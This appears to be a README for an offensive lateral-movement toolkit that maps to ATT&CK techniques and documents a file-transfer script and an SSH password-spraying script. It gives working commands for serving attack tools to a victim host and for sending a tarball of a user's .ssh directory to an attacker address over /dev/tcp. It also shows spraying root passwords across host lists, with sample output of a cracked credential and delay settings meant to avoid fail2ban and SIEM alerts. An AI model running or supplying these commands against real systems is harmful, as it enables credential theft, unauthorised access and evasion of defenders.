# lateral/

File transfer between hosts using Bash-native channels and tools commonly present on minimal Linux installs.

---

## Scripts

### `tcp_transfer.sh` — File transfer via /dev/tcp, nc, and curl

**ATT&CK:** T1570 — Lateral Tool Transfer

Four modes covering the most common lateral transfer scenarios. Each mode has different dependency requirements — the script reports clearly if a required tool is missing.

```
Mode       Sender needs          Receiver needs
---------  --------------------  ---------------------------
send       bash /dev/tcp         nc listener (recv mode)
recv       —                     nc
serve      python3               curl (fetch mode)
fetch      curl                  python3 http.server (serve mode)
```

---

#### `send` — Push a file via /dev/tcp

The sender reads the file and redirects it into Bash's `/dev/tcp/` pseudo-device. The receiver must have a listener open before the sender runs.

```bash
# 1. On receiver (listen first)
bash tcp_transfer.sh recv 4444 /tmp/payload.sh

# 2. On sender
bash tcp_transfer.sh send /tmp/payload.sh 192.168.56.20 4444
```

The receiver side (`recv` mode) uses `nc -lvnp`. If nc is not available on the receiver, use the `serve/fetch` workflow instead.

**How it works:**
```bash
cat "$file" > /dev/tcp/$host/$port
```
Opening `/dev/tcp/host/port` for writing causes Bash to establish a TCP connection and write the file's bytes directly. Zero additional tools on the sender.

---

#### `serve` — Serve files over HTTP

Starts a temporary HTTP server in the target directory using `python3 -m http.server`. The receiving host pulls the file with `curl` or any HTTP client.

```bash
# On attacker — serve a directory
bash tcp_transfer.sh serve /tmp/tools 8080

# On victim — pull the file (fully native with curl)
bash tcp_transfer.sh fetch http://192.168.56.10:8080/linpeas.sh /tmp/linpeas.sh
```

Serving a single file changes into that file's directory automatically, so the URL is `http://host:port/filename`.

---

#### `fetch` — Pull a file via curl

The simplest mode — just a curl wrapper with clean output. Useful when the source is any HTTP server (attacker's machine, S3 pre-signed URL, GitHub releases, etc.).

```bash
bash tcp_transfer.sh fetch http://192.168.56.10:8080/tool.sh /tmp/tool.sh
bash tcp_transfer.sh fetch https://github.com/.../releases/download/v1/tool /tmp/tool
```

---

## Workflow examples

**Scenario 1 — Restricted pivot (no nc on victim, bash + curl available):**
```bash
# Attacker serves tools
bash tcp_transfer.sh serve /opt/tools 8080

# Victim pulls
bash tcp_transfer.sh fetch http://attacker:8080/scan.sh /tmp/scan.sh
chmod +x /tmp/scan.sh
```

**Scenario 2 — Exfiltrate a file back to attacker (nc available):**
```bash
# Attacker listens
bash tcp_transfer.sh recv 4444 /tmp/loot.tar.gz

# Victim sends
tar czf - /home/user/.ssh | bash -c 'cat > /dev/tcp/attacker_ip/4444'
```

**Scenario 3 — Machine A to Machine B with only /dev/tcp + nc:**
```bash
# Machine B — listen
nc -lvnp 9001 > /tmp/received.sh

# Machine A — send
bash tcp_transfer.sh send /tmp/scan.sh 192.168.56.200 9001
```

---

### `ssh_spray.sh` — SSH password spray

**ATT&CK:** T1110.003 — Brute Force: Password Spraying

SSH password spray across a host list using `SSH_ASKPASS` — no `sshpass` or `expect` required. Pre-checks port 22 via `/dev/tcp/` before attempting each host. Stops at the first valid credential per host to minimize lockout risk.

```bash
# Single user, password file
bash ssh_spray.sh -l root -P passwords.txt -H hosts.txt

# Single password across user list (classic spray)
bash ssh_spray.sh -L users.txt -p Summer2024! -H hosts.txt -d 30 -o creds.txt

# Single credential check
bash ssh_spray.sh -l admin -p P@ssw0rd -H hosts.txt
```

**Output:**
```
[*] SSH spray — 1 user(s) × 347 password(s) × 12 host(s)
[!] No delay — use -d 30+ in production to avoid fail2ban

[*] Spraying: 10.10.10.20
[+] VALID: root : Acero2024 @ 10.10.10.20
[*] 10.10.10.25: port 22 closed — skipping

[*] Spray complete — 1 valid credential(s) found
```

**How it works (SSH_ASKPASS):**

A tiny helper script is written to `/dev/shm` (in-memory, no disk write) that `printf`s the password. SSH reads it when `DISPLAY` is set and no controlling TTY is present. `setsid` detaches from the TTY to trigger the `SSH_ASKPASS` mechanism:

```bash
SSH_ASKPASS="/dev/shm/.ssh_askXXX" \
SSH_ASKPASS_REQUIRE=force \
DISPLAY=:0 \
setsid ssh -o PasswordAuthentication=yes -o PubkeyAuthentication=no \
    "$user@$host" exit
```

Exit code 0 = success, 255 = connection error (skips remaining passwords), 1 = wrong credential.

**Delay recommendation by environment:**

| Environment | Recommended `-d` | Reason |
|-------------|-----------------|--------|
| Lab / CTF | 0 | No fail2ban or IDS |
| Corporate internal | 30–60s | fail2ban default = 5 failures in 10 min |
| Production / hardened | 300s+ | Strict lockout + SIEM alerting |

**Chain with other scripts:**
```bash
# Build host list from known_hosts + tcp scan
bash ssh_harvest.sh -q | grep "known_hosts" > /tmp/kh.txt   # known hosts
bash ../recon/tcp_scan.sh -p 22 192.168.1 > /tmp/ssh_hosts.txt

# Spray
bash ssh_spray.sh -l root -P /tmp/passwords.txt -H /tmp/ssh_hosts.txt -d 30 -o /tmp/creds.txt
```
